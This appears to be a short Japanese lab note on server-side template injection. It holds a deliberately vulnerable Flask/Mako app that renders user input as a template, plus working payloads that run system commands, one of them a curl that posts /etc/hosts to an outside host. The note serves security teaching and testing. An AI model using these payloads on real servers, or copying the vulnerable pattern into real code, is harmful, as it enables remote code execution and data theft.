# サーバーサイドテンプレートインジェクション

## 脆弱なソースコード　（python Mako）

### server.py

```
# for this we need to install flask
from flask import *
from mako.template import Template


app = Flask(__name__)

@app.route('/',methods=['GET', 'POST'])
def base():
    person = ""
    if request.method == 'POST':
      if request.form['name']:
        person = request.form['name']
	
    template = '<!DOCTYPE html><html><body>\
    <form action="/" method="post">\
      First name:<br>\
      <input type="text" name="name" value="">\
      <input type="submit" value="Submit">\
    </form><h2>Hello %s! </h2></body></html>' % person
    return Template(template).render(data="world")


if __name__=="__main__":
	app.run("0.0.0.0",port = 5072,debug=False)

```

### Dockerfile

```

```


## 攻撃する方法

`${__import__("subprocess").check_output("ls")}`

`${self.module.cache.util.os.system("sleep 5")}`

`${self.module.runtime.util.os.system("id")}`

`${self.module.runtime.util.os.system("curl -XPOST http://bogus.jp/postaccess.php -d @/etc/hosts")}`


https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md


